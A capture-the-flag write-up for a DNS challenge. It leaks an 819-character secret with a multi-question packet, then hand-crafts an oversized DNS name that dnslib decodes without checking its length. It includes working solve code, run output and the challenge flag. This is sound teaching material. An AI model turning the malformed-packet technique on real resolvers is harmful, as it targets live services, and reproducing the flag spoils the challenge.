# insider-info

**Category:** Misc | **Difficulty:** Medium | **Flag:** `UMDCTF{5Ur31Y_N0_0N3_W111_N071C3_MY_1N51D3r_7r4D1N6}`

## TL;DR

A TCP service proxies exactly **2** DNS packets to a local dnslib resolver. The flag is only returned when you query a 843-byte "magic" subdomain built from a random 819-char secret — which you have to reconstruct first. The trick is (1) pack all 819 index queries into a single DNS packet to leak the whole secret at once, then (2) hand-craft the raw wire-format DNS packet to bypass dnslib's 255-byte name length limit and trigger the flag response.

## What We're Given

A netcat endpoint (`challs.umdctf.io:32323`) and the source code for the server, `dns_server.py`.

From the description: *"What better way to hide inside info on the Internet?"* — cute nod to DNS as a covert channel, which is exactly what we're exploiting.

## Initial Recon

Reading `dns_server.py` tells us everything about how the service works, so let's walk through it.

On startup, the server generates a random 819-character secret from ASCII letters and constructs a "magic" subdomain:

```python
k = 819
secret = random.choices(string.ascii_letters, k=k)
subdomain = '.'.join([''.join(secret[i:i+63]) for i in range(0, k - 63 + 1, 63)])
```

That splits the 819 chars into 13 labels of 63 characters each, joined by dots. The resulting name is `<63chars>.<63chars>. ... .inside.info` — 843 bytes total.

The resolver has three behaviors:

1. If `qname == subdomain + ".inside.info"` → return the flag as a TXT record
2. If `qname` matches `*.inside.info` and the first label is an integer → return `secret[index]` (one character)
3. Everything else → NXDOMAIN

And at the bottom, the critical constraint:

```python
for _ in range(2):
    # read a length-prefixed packet, forward to DNS, send response back
```

**Exactly 2 queries.** No more. The framing is a 2-byte big-endian length prefix, then the raw DNS packet bytes.

So the puzzle is: we need to reconstruct 819 characters of secret (normally requiring 819 queries) and then query the magic name (which is too long for DNS anyway) — all within 2 packets.

## The Vulnerability / Trick

There are two separate tricks here, stacked on top of each other.

### Trick 1: Multi-question DNS packet

The DNS protocol spec allows multiple questions in a single packet — the `QDCOUNT` field in the header says how many questions follow. Most real-world DNS clients send one question per packet, but the spec doesn't require that.

Here's the key loop in the resolver:

```python
for question in request.questions:
    # ...
    index = int(qname.label[0])
    reply.add_answer(RR(qname, QTYPE.TXT, rdata=TXT(secret[index])))
```

The server iterates over *all* questions and adds an answer for each one. So if we send 819 questions in a single packet (`0.inside.info`, `1.inside.info`, ..., `818.inside.info`), we get 819 answers back — the entire secret — in one round trip.

That uses up query 1. Query 2 can then send the magic subdomain.

### Trick 2: DNS name length limit bypass

Here's where it gets fun. DNS names have a hard limit of 255 bytes total in wire format. The 843-byte magic name is way over that. If we try to use dnslib to build a packet with this name, it raises `DNSLabelError: Domain label too long` and refuses to encode it.

But the server uses dnslib to *decode* incoming packets, and dnslib's decoder doesn't enforce the length limit — it just reads however many bytes the label length field says. So the server will happily parse an oversized name.

The fix is to skip dnslib entirely for query 2 and hand-craft the raw DNS wire format ourselves. DNS packets aren't complicated — a 12-byte fixed header followed by the question section — and a domain name in wire format is just `[length byte][label bytes]...` repeated for each label, terminated by a zero byte.

This is a parser asymmetry bug: the encoder validates, the decoder does not. We exploit the gap between them.

## Building the Exploit

### Step 1 — Query 1: pack 819 questions into one packet

dnslib makes this easy. We build a `DNSRecord` and call `add_question` 819 times:

```python
q = DNSRecord(DNSHeader(id=0x1234, rd=0))
for i in range(819):
    q.add_question(DNSQuestion(f"{i}.inside.info", QTYPE.TXT))

pkt = q.pack()
io.send(len(pkt).to_bytes(2, "big") + pkt)
```

We prefix the packet with its 2-byte length (that's the framing the server expects). The resulting packet is large — it has 819 question entries — but that's fine because DNS over TCP (which is what this is, via the proxy) doesn't have the 512-byte UDP limit.

Parsing the response: each answer's record name tells us the index, and the TXT data gives us the character at that index:

```python
r = DNSRecord.parse(resp)
secret = [None] * 819
for rr in r.rr:
    idx = int(str(rr.rname).split('.')[0])
    char = str(rr.rdata).strip('"')
    secret[idx] = char

secret_str = ''.join(secret)
```

### Step 2 — Reconstruct the magic name

Same logic as the server uses to build `subdomain`:

```python
subdomain = '.'.join([secret_str[i:i+63] for i in range(0, 819 - 63 + 1, 63)])
target = subdomain + ".inside.info"
```

`target` is 843 bytes. dnslib will refuse to pack this.

### Step 3 — Query 2: hand-craft the wire packet

DNS wire format is surprisingly readable. The fixed 12-byte header is six 16-bit fields: ID, flags, QDCOUNT, ANCOUNT, NSCOUNT, ARCOUNT. Then the question section follows immediately.

A domain name in wire format: for each label, write one byte for the label's length, then the label bytes. End with a null byte (`\x00`).

```python
import struct

# Header: id=0x4321, flags=0 (standard query), 1 question, 0 everything else
header = struct.pack("!HHHHHH", 0x4321, 0x0000, 1, 0, 0, 0)

# Encode the name manually, label by label
qname_wire = b""
for label in target.split("."):
    if label:
        qname_wire += bytes([len(label)]) + label.encode()
qname_wire += b"\x00"  # terminator

# qtype=TXT (16), qclass=IN (1)
question = qname_wire + struct.pack("!HH", 16, 1)

pkt2 = header + question
io.send(len(pkt2).to_bytes(2, "big") + pkt2)
```

The server's dnslib decoder reads this without complaint. The resolver checks `qname == subdomain + ".inside.info"`, it matches, and back comes the flag TXT record.

## Running It

```
$ python3 solve.py
[+] Opening connection to challs.umdctf.io on port 32323: Done
[*] Q1 packet size: 22498
[*] Got 819 answers
[*] Secret: KhwXBQbVxMZJeMJYcEtJiTSLDfePMqoCMqRsOwAlBkWQiHFJiKUmQVuXFqAYPinMFBIAj...
[*] Target len: 843
[*] Q2 packet size: 858
[+] flag.inside.info "UMDCTF{5Ur31Y_N0_0N3_W111_N071C3_MY_1N51D3r_7r4D1N6}"
[*] Closed connection to challs.umdctf.io port 32323
```

There it is. The flag comes back as a TXT record on `flag.inside.info`.

`UMDCTF{5Ur31Y_N0_0N3_W111_N071C3_MY_1N51D3r_7r4D1N6}`

## Key Takeaways

- **Multi-question DNS packets are real and underused in CTF.** The DNS spec allows multiple questions per packet. Most resolvers ignore the extra questions, but if a server iterates over `request.questions` and answers each one, you can batch hundreds of queries into a single round trip.

- **Encoder validation != decoder validation.** This is a recurring pattern in protocol libraries. The encoder enforces the spec (255-byte name limit) to avoid sending malformed data; the decoder often doesn't, to be permissive with real-world traffic. When you need to send something "technically invalid" to a server, bypass the encoder and write raw bytes.

- **DNS wire format is simple enough to hand-craft.** A 12-byte header, then labels prefixed with their length, terminated by `\x00`, then 4 bytes for qtype/qclass. No magic needed — `struct.pack` and a loop get you there.

- **Note the Python 2 syntax tell.** The `except ValueError, IndexError:` syntax is Python 2 only (Python 3 uses `except (ValueError, IndexError):`). This was a useful signal that the server was running an older runtime, which can matter for other vulnerability hunting — though here we didn't need to exploit it directly.

- **Read the constraint first.** "Exactly 2 queries" is the whole puzzle. Once you internalize that constraint, the multi-question trick becomes an obvious direction to explore.
